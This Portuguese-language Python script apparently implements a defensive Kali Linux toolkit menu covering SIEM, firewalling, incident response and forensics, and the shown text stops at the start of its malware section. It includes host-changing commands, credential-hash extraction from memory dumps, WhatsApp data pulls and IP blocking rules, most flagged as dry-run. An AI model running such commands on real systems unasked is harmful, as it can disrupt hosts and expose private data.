#!/usr/bin/env python3
# ╔══════════════════════════════════════════════════════════════════════════════╗
# ║          AOFR TECH · KALI LINUX CYBERSECURITY TOOLKIT · ANGOLA 2025        ║
# ║          Atitude · Orientação · Força · Resultado                           ║
# ║          Autor: Alfredo Ociola Francisco Romano                             ║
# ║          Versão: 1.0 · Uso Exclusivo Profissional e Ético                  ║
# ╚══════════════════════════════════════════════════════════════════════════════╝

import subprocess
import sys
import os
import time
import shlex
import datetime
import shutil
from typing import Optional

# ─────────────────────────────────────────────
#  CORES ANSI
# ─────────────────────────────────────────────
class C:
    RESET   = "\033[0m"
    BOLD    = "\033[1m"
    DIM     = "\033[2m"
    CYAN    = "\033[96m"
    ORANGE  = "\033[38;5;214m"
    GREEN   = "\033[92m"
    PURPLE  = "\033[95m"
    RED     = "\033[91m"
    YELLOW  = "\033[93m"
    PINK    = "\033[38;5;213m"
    WHITE   = "\033[97m"
    BG_DARK = "\033[48;5;233m"
    LINE    = "\033[38;5;238m"

AREA_COLORS = {
    1: C.CYAN,
    2: C.ORANGE,
    3: C.GREEN,
    4: C.PURPLE,
    5: C.RED,
    6: C.YELLOW,
    7: C.PINK,
}

# ─────────────────────────────────────────────
#  BANNER
# ─────────────────────────────────────────────
def banner():
    os.system("clear" if os.name == "posix" else "cls")
    w = shutil.get_terminal_size((100, 30)).columns
    print(C.CYAN + "═" * w + C.RESET)
    print(C.BOLD + C.CYAN + r"""
   █████╗  ██████╗ ███████╗██████╗     ████████╗███████╗ ██████╗██╗  ██╗
  ██╔══██╗██╔═══██╗██╔════╝██╔══██╗    ╚══██╔══╝██╔════╝██╔════╝██║  ██║
  ███████║██║   ██║█████╗  ██████╔╝       ██║   █████╗  ██║     ███████║
  ██╔══██║██║   ██║██╔══╝  ██╔══██╗       ██║   ██╔══╝  ██║     ██╔══██║
  ██║  ██║╚██████╔╝██║     ██║  ██║       ██║   ███████╗╚██████╗██║  ██║
  ╚═╝  ╚═╝ ╚═════╝ ╚═╝     ╚═╝  ╚═╝       ╚═╝   ╚══════╝ ╚═════╝╚═╝  ╚═╝
""" + C.RESET)
    print(C.ORANGE + C.BOLD + "  ⬡  Atitude · Orientação · Força · Resultado  ⬡".center(w) + C.RESET)
    print(C.DIM + "  Alfredo Ociola Francisco Romano · Kali Linux CyberKit · Angola 2025".center(w) + C.RESET)
    print(C.CYAN + "═" * w + C.RESET)
    print()

# ─────────────────────────────────────────────
#  UTILITÁRIOS DE UI
# ─────────────────────────────────────────────
def section_header(num: int, title: str, subtitle: str):
    color = AREA_COLORS.get(num, C.CYAN)
    w = shutil.get_terminal_size((100, 30)).columns
    print()
    print(color + "▓" * w + C.RESET)
    print(color + C.BOLD + f"  ÁREA {num:02d}  ·  {title}" + C.RESET)
    print(C.DIM + f"  {subtitle}" + C.RESET)
    print(color + "▓" * w + C.RESET)

def subsection(title: str, area: int = 1):
    color = AREA_COLORS.get(area, C.CYAN)
    print()
    print(color + f"  ┌─ {title} " + "─" * max(0, 60 - len(title)) + "┐" + C.RESET)

def cmd_info(desc: str):
    print(C.DIM + f"  │  ℹ  {desc}" + C.RESET)

def print_cmd(cmd: str):
    print(C.DIM + "  │  " + C.RESET + C.WHITE + "$ " + C.GREEN + cmd + C.RESET)

def success(msg: str):
    print(C.GREEN + f"  │  ✔  {msg}" + C.RESET)

def warn(msg: str):
    print(C.YELLOW + f"  │  ⚠  {msg}" + C.RESET)

def error(msg: str):
    print(C.RED + f"  │  ✘  {msg}" + C.RESET)

def info(msg: str):
    print(C.CYAN + f"  │  ►  {msg}" + C.RESET)

def divider(area: int = 1):
    color = AREA_COLORS.get(area, C.CYAN)
    print(color + "  └" + "─" * 68 + "┘" + C.RESET)

def scenario_header(title: str):
    w = shutil.get_terminal_size((100, 30)).columns
    print()
    print(C.GREEN + "  ╔" + "═" * (w - 4) + "╗" + C.RESET)
    print(C.GREEN + C.BOLD + f"  ║  ⬡ CENÁRIO REAL · {title}".ljust(w - 2) + "║" + C.RESET)
    print(C.GREEN + "  ╚" + "═" * (w - 4) + "╝" + C.RESET)

def pause_menu():
    print()
    print(C.DIM + "  Pressione " + C.CYAN + "ENTER" + C.DIM + " para continuar ou " +
          C.ORANGE + "q+ENTER" + C.DIM + " para voltar ao menu..." + C.RESET)
    r = input("  > ").strip().lower()
    return r != "q"

# ─────────────────────────────────────────────
#  EXECUTOR DE COMANDOS
# ─────────────────────────────────────────────
def run(cmd: str, dry: bool = False, timeout: int = 30,
        capture: bool = False, shell: bool = True) -> Optional[str]:
    """
    Executa um comando shell.
    dry=True  → apenas exibe, não executa (modo seguro para comandos destrutivos).
    capture=True → retorna stdout como string.
    """
    print_cmd(cmd)
    if dry:
        warn("Modo DRY-RUN · Comando não executado (requer autorização / ambiente específico)")
        return None
    try:
        result = subprocess.run(
            cmd, shell=shell, text=True,
            capture_output=capture,
            timeout=timeout
        )
        if capture:
            return result.stdout.strip()
        if result.returncode == 0:
            success(f"Concluído (exit {result.returncode})")
        else:
            warn(f"Exit code {result.returncode}")
        return None
    except subprocess.TimeoutExpired:
        warn(f"Timeout após {timeout}s")
    except FileNotFoundError as e:
        error(f"Ferramenta não encontrada: {e}")
    except Exception as e:
        error(f"Erro: {e}")
    return None

def check_tool(name: str) -> bool:
    return shutil.which(name) is not None

# ─────────────────────────────────────────────
#  ÁREA 01 · ANALISTA DE SEGURANÇA
# ─────────────────────────────────────────────
def area_01():
    section_header(1, "ANALISTA DE SEGURANÇA", "Blue Team · SIEM · Monitoramento · Threat Intelligence")

    # 1.1 Wazuh SIEM
    subsection("1.1 · WAZUH SIEM — Instalação e Gestão", 1)
    cmd_info("Instalar Wazuh All-in-One (Manager + Dashboard)")
    run("curl -sO https://packages.wazuh.com/4.7/wazuh-install.sh", dry=True)
    run("sudo bash wazuh-install.sh -a", dry=True)
    cmd_info("Verificar status dos serviços")
    run("sudo systemctl status wazuh-manager --no-pager 2>/dev/null || echo 'wazuh-manager não instalado'")
    run("sudo systemctl status wazuh-dashboard --no-pager 2>/dev/null || echo 'wazuh-dashboard não instalado'")
    cmd_info("Verificar agentes conectados")
    run("sudo /var/ossec/bin/agent_control -l 2>/dev/null || echo 'Wazuh não instalado neste sistema'")
    divider(1)

    # 1.2 Elastic SIEM
    subsection("1.2 · ELASTIC SIEM (ELK) — Docker Deploy", 1)
    cmd_info("Verificar se Docker está disponível")
    if check_tool("docker"):
        run("docker ps --format 'table {{.Names}}\\t{{.Status}}' 2>/dev/null | head -10")
        cmd_info("Pull imagem Elasticsearch 8.12.0")
        run("docker pull docker.elastic.co/elasticsearch/elasticsearch:8.12.0", dry=True)
        cmd_info("Iniciar Elasticsearch")
        run('docker run -d --name elasticsearch -e "discovery.type=single-node" -e "ELASTIC_PASSWORD=Angola@2025" -p 9200:9200 elasticsearch:8.12.0', dry=True)
        cmd_info("Iniciar Kibana")
        run('docker run -d --name kibana -e "ELASTICSEARCH_HOSTS=http://elasticsearch:9200" --link elasticsearch -p 5601:5601 kibana:8.12.0', dry=True)
    else:
        warn("Docker não encontrado. Instale com: sudo apt install docker.io -y")
    cmd_info("Instalar Filebeat")
    run("sudo apt install filebeat -y 2>/dev/null || echo 'apt não disponível'", dry=True)
    divider(1)

    # 1.3 Análise de Logs
    subsection("1.3 · ANÁLISE DE LOGS EM TEMPO REAL", 1)
    cmd_info("Últimas 20 linhas do syslog")
    run("sudo tail -20 /var/log/syslog 2>/dev/null || sudo journalctl -n 20 --no-pager 2>/dev/null || echo 'Log não disponível'")
    cmd_info("Tentativas de login SSH falhadas (top IPs)")
    run("grep 'Failed password' /var/log/auth.log 2>/dev/null | awk '{print $11}' | sort | uniq -c | sort -rn | head -20 || echo 'auth.log não disponível ou sem registos'")
    cmd_info("Logins SSH bem-sucedidos")
    run("grep 'Accepted password\\|Accepted publickey' /var/log/auth.log 2>/dev/null | tail -20 || echo 'Sem registos'")
    cmd_info("IPs suspeitos (fora de rede interna)")
    run("grep 'Accepted' /var/log/auth.log 2>/dev/null | grep -v '192.168\\|10\\.\\|172\\.16' | tail -10 || echo 'Sem resultados'")
    cmd_info("Erros HTTP Apache/Nginx")
    run("grep '400\\|401\\|403\\|500' /var/log/apache2/access.log 2>/dev/null | tail -20 || echo 'Log Apache não disponível'")
    divider(1)

    # 1.4 Threat Intelligence
    subsection("1.4 · THREAT INTELLIGENCE — Verificação de IOCs", 1)
    IP_SUSPEITO = "185.220.101.45"
    cmd_info(f"Verificar IP suspeito: {IP_SUSPEITO} via VirusTotal API")
    run(f'curl -s "https://www.virustotal.com/api/v3/ip_addresses/{IP_SUSPEITO}" -H "x-apikey: SEU_API_KEY_VIRUSTOTAL" | python3 -m json.tool 2>/dev/null | grep -A3 "last_analysis_stats"', dry=True)
    cmd_info("Verificar hash de ficheiro suspeito")
    run("sha256sum /bin/ls 2>/dev/null | head -1")
    cmd_info("Verificar domínio malicioso via VirusTotal")
    run('curl -s "https://www.virustotal.com/api/v3/domains/malicious-c2.ru" -H "x-apikey: SEU_API_KEY" | python3 -m json.tool 2>/dev/null | grep "malicious"', dry=True)
    cmd_info("Bloquear IP malicioso via iptables")
    run(f"sudo iptables -I INPUT -s {IP_SUSPEITO} -j DROP", dry=True)
    run(f"sudo iptables -I OUTPUT -d {IP_SUSPEITO} -j DROP", dry=True)
    run("sudo iptables-save | sudo tee /etc/iptables/rules.v4", dry=True)
    divider(1)

    # 1.5 Correlação de Eventos SIEM
    subsection("1.5 · CORRELAÇÃO DE EVENTOS — Regras Wazuh", 1)
    cmd_info("Criar regra de alerta Wazuh para brute force SSH")
    RULE_CONTENT = '''<rule id="100001" level="10" frequency="5" timeframe="60">
  <if_matched_sid>5760</if_matched_sid>
  <same_source_ip />
  <description>Brute Force SSH detectado - Angola SOC</description>
  <group>authentication_failures,pci_dss_10.2.4</group>
</rule>'''
    info(f"Conteúdo da regra:\n{RULE_CONTENT}")
    run("sudo systemctl restart wazuh-manager 2>/dev/null || echo 'Wazuh não instalado'", dry=True)
    cmd_info("Ver alertas críticos Wazuh (level >= 10)")
    run("sudo cat /var/ossec/logs/alerts/alerts.json 2>/dev/null | python3 -c \"import sys,json; [print(json.dumps(e,indent=2)) for e in (json.loads(l) for l in sys.stdin) if e.get('rule',{}).get('level',0)>=10]\" 2>/dev/null | head -40 || echo 'Wazuh não instalado'")
    divider(1)

    # 1.6 OpenVAS
    subsection("1.6 · OPENVAS + NMAP — Gestão de Vulnerabilidades", 1)
    cmd_info("Instalar e iniciar OpenVAS")
    run("sudo apt install openvas -y 2>/dev/null", dry=True)
    run("sudo gvm-setup 2>/dev/null", dry=True)
    cmd_info("Verificar setup do OpenVAS")
    run("sudo gvm-check-setup 2>/dev/null || echo 'OpenVAS não instalado'")
    cmd_info("Nmap scan de vulnerabilidades NSE")
    TARGET = "127.0.0.1"
    run(f"nmap -sV --script=default,safe {TARGET} -oN /tmp/scan_aofr.txt 2>/dev/null | head -30" if check_tool("nmap") else "echo 'nmap não encontrado'")
    divider(1)

    # Cenário Real
    scenario_header("LOGIN SUSPEITO — BANCO ANGOLANO")
    cmd_info("PASSO 1 · Verificar histórico de logins no SIEM")
    run("grep 'Failed password' /var/log/auth.log 2>/dev/null | tail -10 || echo 'Sem registos'")
    cmd_info("PASSO 2 · Verificar reputação de IP via AbuseIPDB")
    run('curl -s "https://api.abuseipdb.com/api/v2/check" -G --data-urlencode "ipAddress=91.108.4.0" -H "Key: SEU_KEY" | python3 -m json.tool 2>/dev/null | grep "abuseConfidenceScore"', dry=True)
    cmd_info("PASSO 3 · Bloqueio imediato do IP suspeito")
    run("sudo iptables -I INPUT -s 91.108.4.0 -j DROP", dry=True)
    run("sudo iptables -I INPUT -s 91.108.4.0/24 -j DROP", dry=True)
    cmd_info("PASSO 4 · Reset de password e activação de MFA")
    run("net user director_financeiro * /domain", dry=True)
    cmd_info("PASSO 5 · Adicionar IP ao blocklist permanente")
    run("echo '91.108.4.0/24' | sudo tee -a /etc/hosts.deny", dry=True)
    cmd_info("PASSO 6 · Criar alerta no TheHive")
    run('curl -XPOST http://thehive:9000/api/alert -H "Authorization: Bearer API_KEY" -H "Content-Type: application/json" -d \'{"title":"Login Suspeito BAI","severity":2,"type":"external"}\'', dry=True)
    divider(1)

    pause_menu()

# ─────────────────────────────────────────────
#  ÁREA 02 · ENGENHEIRO DE SEGURANÇA
# ─────────────────────────────────────────────
def area_02():
    section_header(2, "ENGENHEIRO DE SEGURANÇA", "Arquitectura · Firewall · VPN · DevSecOps · Hardening")

    # 2.1 Firewall iptables
    subsection("2.1 · IPTABLES — Firewall Profissional", 2)
    cmd_info("Política base restritiva (DROP tudo, permitir só necessário)")
    run("sudo iptables -F", dry=True)
    run("sudo iptables -P INPUT DROP", dry=True)
    run("sudo iptables -P FORWARD DROP", dry=True)
    run("sudo iptables -P OUTPUT ACCEPT", dry=True)
    cmd_info("Permitir loopback e conexões estabelecidas")
    run("sudo iptables -A INPUT -i lo -j ACCEPT", dry=True)
    run("sudo iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT", dry=True)
    cmd_info("Permitir SSH apenas da rede interna")
    run("sudo iptables -A INPUT -p tcp --dport 22 -s 192.168.10.0/24 -j ACCEPT", dry=True)
    cmd_info("Permitir HTTP/HTTPS")
    run("sudo iptables -A INPUT -p tcp --dport 443 -j ACCEPT", dry=True)
    run("sudo iptables -A INPUT -p tcp --dport 80 -j ACCEPT", dry=True)
    cmd_info("Rate limit SSH (anti brute-force)")
    run("sudo iptables -A INPUT -p tcp --dport 22 -m recent --set --name SSH", dry=True)
    run("sudo iptables -A INPUT -p tcp --dport 22 -m recent --update --seconds 60 --hitcount 4 --name SSH -j DROP", dry=True)
    cmd_info("Bloquear pacotes inválidos")
    run("sudo iptables -A INPUT -m state --state INVALID -j DROP", dry=True)
    cmd_info("Listar regras activas actuais")
    run("sudo iptables -L -n -v --line-numbers 2>/dev/null || echo 'Sem permissão sudo'")
    divider(2)

    # 2.2 Hardening
    subsection("2.2 · HARDENING — CIS Benchmarks Linux", 2)
    cmd_info("Instalar e executar Lynis (auditoria de hardening)")
    run("sudo apt install lynis -y 2>/dev/null", dry=True)
    run("sudo lynis audit system --quick 2>/dev/null | tail -20 || echo 'Lynis não instalado'")
    cmd_info("Desactivar serviços desnecessários")
    run("sudo systemctl disable bluetooth cups avahi-daemon -q 2>/dev/null || echo 'Serviços já desactivados ou inexistentes'", dry=True)
    cmd_info("Verificar sshd_config — configuração segura")
    run("cat /etc/ssh/sshd_config 2>/dev/null | grep -E 'Protocol|PermitRootLogin|MaxAuthTries|PasswordAuthentication' || echo 'sshd_config não disponível'")
    cmd_info("Verificar sysctl.conf — parâmetros de segurança")
    run("sysctl net.ipv4.ip_forward net.ipv4.tcp_syncookies kernel.randomize_va_space 2>/dev/null")
    cmd_info("Portas abertas (superfície de ataque)")
    run("sudo ss -tulpn 2>/dev/null | grep LISTEN || netstat -tulpn 2>/dev/null | grep LISTEN")
    divider(2)

    # 2.3 WireGuard VPN
    subsection("2.3 · WIREGUARD VPN — Configuração Servidor", 2)
    cmd_info("Instalar WireGuard")
    run("sudo apt install wireguard -y 2>/dev/null", dry=True)
    cmd_info("Gerar par de chaves (servidor)")
    run("wg genkey | sudo tee /etc/wireguard/server_private.key | wg pubkey | sudo tee /etc/wireguard/server_public.key", dry=True)
    cmd_info("Gerar par de chaves (cliente)")
    run("wg genkey | tee client_private.key | wg pubkey > client_public.key", dry=True)
    cmd_info("Verificar status WireGuard")
    run("sudo wg show 2>/dev/null || echo 'WireGuard não activo'")
    divider(2)

    # 2.4 DevSecOps
    subsection("2.4 · DEVSECOPS — Pipeline CI/CD Seguro", 2)
    cmd_info("SAST — Semgrep: análise estática de código")
    if check_tool("semgrep"):
        run("semgrep --config auto /tmp --json 2>/dev/null | python3 -m json.tool 2>/dev/null | head -30")
    else:
        run("pip3 install semgrep 2>/dev/null", dry=True)
        warn("Semgrep não instalado. Execute: pip3 install semgrep")
    cmd_info("SCA — Safety: análise de dependências Python vulneráveis")
    if check_tool("safety"):
        run("safety check 2>/dev/null | tail -20")
    else:
        warn("Safety não instalado. Execute: pip3 install safety")
    cmd_info("Container scan — Trivy")
    if check_tool("trivy"):
        run("trivy image --severity CRITICAL,HIGH nginx:latest 2>/dev/null | head -30")
    else:
        warn("Trivy não instalado. Execute: sudo apt install trivy -y")
    cmd_info("Scan de segredos no código — detect-secrets")
    if check_tool("detect-secrets"):
        run("detect-secrets scan . 2>/dev/null | python3 -m json.tool 2>/dev/null | head -20")
    else:
        warn("detect-secrets não instalado. Execute: pip3 install detect-secrets")
    divider(2)

    # Cenário Real
    scenario_header("IMPLEMENTAÇÃO ZERO TRUST — BANCO ANGOLANO")
    cmd_info("PASSO 1 · Inventário de activos e utilizadores")
    run("nmap -sn 192.168.0.0/24 -oG /tmp/hosts_activos.txt 2>/dev/null | head -20" if check_tool("nmap") else "echo 'nmap não encontrado'", dry=True)
    cmd_info("PASSO 2 · Listar interfaces de rede")
    run("ip link show 2>/dev/null || ifconfig 2>/dev/null | head -30")
    cmd_info("PASSO 3 · Segmentação com VLANs")
    run("sudo ip link add link eth0 name eth0.100 type vlan id 100 2>/dev/null", dry=True)
    run("sudo ip link add link eth0 name eth0.200 type vlan id 200 2>/dev/null", dry=True)
    cmd_info("PASSO 4 · Regras de micro-segmentação")
    run("sudo iptables -A FORWARD -i eth0.100 -o eth0.200 -j DROP", dry=True)
    run("sudo iptables -A FORWARD -i eth0.200 -o eth0.100 -j DROP", dry=True)
    cmd_info("PASSO 5 · Capturar tráfego entre VLANs")
    run("sudo tcpdump -i eth0 -n -c 10 2>/dev/null || echo 'tcpdump não disponível ou sem interface eth0'", dry=True)
    divider(2)

    pause_menu()

# ─────────────────────────────────────────────
#  ÁREA 03 · RESPOSTA A INCIDENTES
# ─────────────────────────────────────────────
def area_03():
    section_header(3, "RESPOSTA A INCIDENTES", "Incident Response · Contenção · Erradicação · Recuperação")

    # 3.1 Triage
    subsection("3.1 · TRIAGE — Colecta de Artefactos Voláteis", 3)
    ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    IR_DIR = f"/tmp/ir_aofr_{ts}"
    cmd_info(f"Criar directório de artefactos: {IR_DIR}")
    run(f"mkdir -p {IR_DIR}")
    cmd_info("1. Processos em execução (RAM)")
    run(f"ps auxf > {IR_DIR}/ir_processos.txt 2>/dev/null && echo 'Guardado: ir_processos.txt'")
    run(f"pstree -p > {IR_DIR}/ir_pstree.txt 2>/dev/null && echo 'Guardado: ir_pstree.txt'")
    cmd_info("2. Conexões de rede activas")
    run(f"ss -tulpn > {IR_DIR}/ir_conexoes.txt 2>/dev/null && echo 'Guardado: ir_conexoes.txt'")
    run(f"netstat -anp > {IR_DIR}/ir_netstat.txt 2>/dev/null || ss -anp > {IR_DIR}/ir_netstat.txt 2>/dev/null")
    cmd_info("3. Utilizadores com sessão activa")
    run(f"who > {IR_DIR}/ir_utilizadores.txt 2>/dev/null && echo 'Guardado: ir_utilizadores.txt'")
    run(f"w > {IR_DIR}/ir_who.txt 2>/dev/null")
    run(f"last -n 50 > {IR_DIR}/ir_logins.txt 2>/dev/null")
    cmd_info("4. Ficheiros abertos por processos")
    run(f"lsof -n > {IR_DIR}/ir_lsof.txt 2>/dev/null && echo 'Guardado: ir_lsof.txt'")
    cmd_info("5. Módulos do kernel carregados")
    run(f"lsmod > {IR_DIR}/ir_modulos.txt 2>/dev/null && echo 'Guardado: ir_modulos.txt'")
    cmd_info("6. Variáveis de ambiente")
    run(f"env > {IR_DIR}/ir_env.txt 2>/dev/null && echo 'Guardado: ir_env.txt'")
    cmd_info("Compactar e calcular hash dos artefactos")
    run(f"tar czf {IR_DIR}/artefactos_{ts}.tgz {IR_DIR}/ir_*.txt 2>/dev/null && echo 'Arquivo criado'")
    run(f"sha256sum {IR_DIR}/artefactos_{ts}.tgz 2>/dev/null > {IR_DIR}/hash_{ts}.txt && cat {IR_DIR}/hash_{ts}.txt")
    cmd_info("Dump de memória RAM com LiME")
    run("sudo apt install lime-forensics-dkms -y 2>/dev/null", dry=True)
    run(f"sudo insmod lime-*.ko 'path={IR_DIR}/ram_dump.lime format=lime' 2>/dev/null", dry=True)
    divider(3)

    # 3.2 Contenção
    subsection("3.2 · CONTENÇÃO — Isolamento e Bloqueio", 3)
    cmd_info("Isolamento de sistema comprometido (bloqueio total)")
    run("sudo iptables -F && sudo iptables -P INPUT DROP && sudo iptables -P OUTPUT DROP", dry=True)
    cmd_info("Permitir apenas SSH do IP de gestão IR")
    run("sudo iptables -A INPUT -s 10.10.10.5 -p tcp --dport 22 -j ACCEPT", dry=True)
    run("sudo iptables -A OUTPUT -d 10.10.10.5 -p tcp --sport 22 -j ACCEPT", dry=True)
    cmd_info("Remover rota default (isolar sem perder acesso SSH)")
    run("sudo ip route del default 2>/dev/null", dry=True)
    run("sudo ip route show 2>/dev/null || echo 'Sem permissão'")
    cmd_info("Bloquear domínio malicioso via /etc/hosts")
    run("echo '0.0.0.0 dominio-malicioso.ru' | sudo tee -a /etc/hosts", dry=True)
    cmd_info("Desactivar conta comprometida")
    run("sudo usermod -L utilizador_comprometido 2>/dev/null", dry=True)
    run("sudo pkill -u utilizador_comprometido 2>/dev/null", dry=True)
    cmd_info("Revogar chaves SSH comprometidas")
    run("sudo ls /home/ 2>/dev/null | head -5")
    divider(3)

    # 3.3 Análise de Causa Raiz
    subsection("3.3 · ANÁLISE — Causa Raiz e Timeline Forense", 3)
    cmd_info("Logs SSH últimas 24h")
    run("sudo journalctl --since '24 hours ago' -u ssh --no-pager 2>/dev/null | tail -30 || echo 'Serviço SSH não encontrado'")
    cmd_info("Ficheiros modificados nas últimas 24h (possível backdoor)")
    run("find /tmp /var/tmp /home -mtime -1 -type f 2>/dev/null | head -20 || echo 'Sem resultados'")
    cmd_info("Ficheiros SUID suspeitos")
    run("find / -perm /4000 -type f 2>/dev/null | grep -v '/usr/bin\\|/usr/sbin\\|/bin\\|/sbin' | head -20 || echo 'Nenhum SUID suspeito encontrado'")
    cmd_info("Verificar cron jobs maliciosos")
    run("cat /etc/crontab 2>/dev/null && ls /etc/cron.*/ 2>/dev/null")
    cmd_info("Serviços com falha")
    run("systemctl list-units --state=failed 2>/dev/null | head -20")
    divider(3)

    # Cenário Real
    scenario_header("RANSOMWARE LOCKBIT — EMPRESA LUANDA")
    cmd_info("PASSO 1 · Contenção imediata")
    run("sudo ip route del default", dry=True)
    run("sudo iptables -P INPUT DROP && sudo iptables -P OUTPUT DROP", dry=True)
    cmd_info("PASSO 2 · Preservar evidências forenses (imagem dd)")
    run("sudo dd if=/dev/sda of=/external_drive/servidor_afectado.img bs=4M status=progress", dry=True)
    cmd_info("PASSO 3 · Identificar extensão do ataque")
    run("find / -name '*.lockbit' -o -name 'README_RANSOM.txt' 2>/dev/null | head -10 || echo 'Nenhum ficheiro LockBit encontrado (sistema limpo)'")
    cmd_info("PASSO 4 · Identificar vector de entrada")
    run("grep 'Accepted' /var/log/auth.log 2>/dev/null | grep -v '192.168' | tail -10 || echo 'Sem logins externos detectados'")
    cmd_info("PASSO 5 · Verificar backups disponíveis")
    run("df -h 2>/dev/null && ls -la /backup/ 2>/dev/null || echo '/backup não existe'")
    info("PASSO 6 · INACOM Angola — Notificação obrigatória em 72h")
    info("  Contacto: +244 222 323 838 | inacom@inacom.gov.ao")
    cmd_info("PASSO 7 · Restauração a partir de backup (restic)")
    run("restic snapshots 2>/dev/null || echo 'restic não instalado ou sem repositório configurado'")
    run("restic restore latest --target /restore --include /dados_criticos/", dry=True)
    divider(3)

    pause_menu()

# ─────────────────────────────────────────────
#  ÁREA 04 · FORENSE DIGITAL
# ─────────────────────────────────────────────
def area_04():
    section_header(4, "FORENSE DIGITAL", "Investigação · Evidências · Cadeia de Custódia · Tribunal")

    # 4.1 Aquisição Forense
    subsection("4.1 · AQUISIÇÃO FORENSE — Disco e Memória RAM", 4)
    cmd_info("Verificar dispositivos disponíveis")
    run("lsblk 2>/dev/null")
    run("sudo fdisk -l 2>/dev/null | grep 'Disk /dev' | head -10")
    cmd_info("Criar imagem forense com dd")
    run("sudo dd if=/dev/sdb of=/external/evidencia_001.dd bs=4M conv=noerror,sync status=progress", dry=True)
    cmd_info("Criar imagem com dcfldd (hash automático)")
    run("sudo apt install dcfldd -y 2>/dev/null", dry=True)
    run("sudo dcfldd if=/dev/sdb hash=sha256 hashlog=/external/hash.log of=/external/evidencia_001.dd", dry=True)
    cmd_info("Criar imagem formato E01 (padrão forense legal)")
    run("sudo apt install ewf-tools -y 2>/dev/null", dry=True)
    run("sudo ewfacquire /dev/sdb", dry=True)
    cmd_info("Calcular hashes de integridade")
    run("sha256sum /bin/ls 2>/dev/null | head -1")
    run("md5sum /bin/ls 2>/dev/null | head -1")
    cmd_info("LiME — Captura de memória RAM")
    run("git clone https://github.com/504ensicsLabs/LiME /tmp/lime_aofr 2>/dev/null", dry=True)
    run("sudo insmod lime-*.ko 'path=/external/ram_dump.lime format=lime' 2>/dev/null", dry=True)
    cmd_info("Montar imagem só leitura")
    run("sudo mkdir -p /mnt/evidencia && sudo mount -o ro,loop,offset=1048576 /external/evidencia_001.dd /mnt/evidencia", dry=True)
    divider(4)

    # 4.2 Autopsy / TSK
    subsection("4.2 · THE SLEUTH KIT (TSK) — Análise de Disco", 4)
    cmd_info("Instalar The Sleuth Kit")
    run("sudo apt install sleuthkit -y 2>/dev/null", dry=True)
    if check_tool("fls"):
        run("fls -r -d /tmp/test.img 2>/dev/null | head -20 || echo 'TSK disponível — forneça imagem como argumento'")
    else:
        warn("sleuthkit não instalado. Execute: sudo apt install sleuthkit -y")
    cmd_info("File carving — recuperar ficheiros eliminados com foremost")
    run("sudo apt install foremost -y 2>/dev/null", dry=True)
    run("foremost -i /dev/sdb -o /tmp/carved_files -t jpg,doc,pdf,xls 2>/dev/null", dry=True)
    cmd_info("Scalpel — alternativa ao foremost")
    run("sudo apt install scalpel -y 2>/dev/null", dry=True)
    run("scalpel /dev/sdb -o /tmp/scalpel_output 2>/dev/null", dry=True)
    divider(4)

    # 4.3 Volatility 3
    subsection("4.3 · VOLATILITY 3 — Análise de Memória RAM", 4)
    cmd_info("Instalar Volatility 3")
    run("git clone https://github.com/volatilityfoundation/volatility3 /opt/volatility3 2>/dev/null && pip3 install -r /opt/volatility3/requirements.txt 2>/dev/null", dry=True)
    vol_path = "/opt/volatility3/vol.py"
    if os.path.exists(vol_path):
        cmd_info("Listar processos Windows em dump de memória")
        run(f"python3 {vol_path} -f /tmp/ram_dump.dmp windows.pslist 2>/dev/null | head -20", dry=True)
        cmd_info("Detectar processos injectados (malfind)")
        run(f"python3 {vol_path} -f /tmp/ram_dump.dmp windows.malfind 2>/dev/null | head -20", dry=True)
        cmd_info("Extrair hashes de passwords da memória")
        run(f"python3 {vol_path} -f /tmp/ram_dump.dmp windows.hashdump 2>/dev/null | head -20", dry=True)
        cmd_info("Conexões de rede activas no momento do dump")
        run(f"python3 {vol_path} -f /tmp/ram_dump.dmp windows.netstat 2>/dev/null | head -20", dry=True)
        cmd_info("Comandos executados (cmd.exe)")
        run(f"python3 {vol_path} -f /tmp/ram_dump.dmp windows.cmdline 2>/dev/null | head -20", dry=True)
    else:
        warn("Volatility 3 não encontrado em /opt/volatility3")
        info("Instale com: git clone https://github.com/volatilityfoundation/volatility3 /opt/volatility3")
    divider(4)

    # 4.4 Forense Móvel
    subsection("4.4 · FORENSE MÓVEL — Android e SQLite", 4)
    cmd_info("Verificar dispositivos Android conectados (ADB)")
    if check_tool("adb"):
        run("adb devices 2>/dev/null")
        cmd_info("Backup completo do dispositivo Android")
        run("adb backup -apk -all -shared -f /tmp/backup_aofr.ab 2>/dev/null", dry=True)
        cmd_info("Extrair dados WhatsApp")
        run("adb pull /sdcard/WhatsApp/ /tmp/whatsapp_backup/ 2>/dev/null", dry=True)
        cmd_info("Listar aplicações instaladas")
        run("adb shell pm list packages 2>/dev/null | head -20")
        cmd_info("Logs do sistema Android")
        run("adb logcat -d 2>/dev/null | tail -20", dry=True)
    else:
        warn("ADB não encontrado. Execute: sudo apt install android-tools-adb -y")
    cmd_info("Extrair metadados EXIF de ficheiros")
    if check_tool("exiftool"):
        run("exiftool /tmp/*.jpg 2>/dev/null | head -30 || echo 'Nenhuma imagem JPG em /tmp'")
    else:
        warn("exiftool não instalado. Execute: sudo apt install libimage-exiftool-perl -y")
    divider(4)

    # Cenário Real
    scenario_header("FRAUDE BANCÁRIA BIC — INVESTIGAÇÃO FORENSE")
    cmd_info("PASSO 1 · Aquisição do smartphone do suspeito")
    run("adb devices 2>/dev/null || echo 'ADB não disponível'")
    cmd_info("PASSO 2 · Calcular hash ANTES da aquisição (cadeia de custódia)")
    run("sha256sum /tmp/backup_aofr.ab 2>/dev/null > /tmp/hash_evidencia.txt && cat /tmp/hash_evidencia.txt || echo 'Backup não disponível'")
    cmd_info("PASSO 3 · Análise SQLite WhatsApp — mensagens sobre transferências")
    run("sqlite3 /tmp/msgstore.db \"SELECT datetime(timestamp/1000,'unixepoch'),data FROM messages WHERE data LIKE '%AOA%' OR data LIKE '%transferência%' LIMIT 20;\" 2>/dev/null || echo 'Base de dados WhatsApp não disponível'")
    cmd_info("PASSO 4 · Correlacionar IP com logs do banco")
    run("grep '15000000' /tmp/access_logs_bic.txt 2>/dev/null | head -10 || echo 'Logs do banco não disponíveis'")
    cmd_info("PASSO 5 · Relatório de integridade para tribunal")
    now = datetime.datetime.now().isoformat()
    info(f"Evidência adquirida em: {now}")
    info("Analista: Alfredo Ociola Francisco Romano | AOFR TECH")
    divider(4)

    pause_menu()

# ─────────────────────────────────────────────
#  ÁREA 05 · ANALISTA DE MALWARE
# ─────────────────────────────────────────────
def area_05():
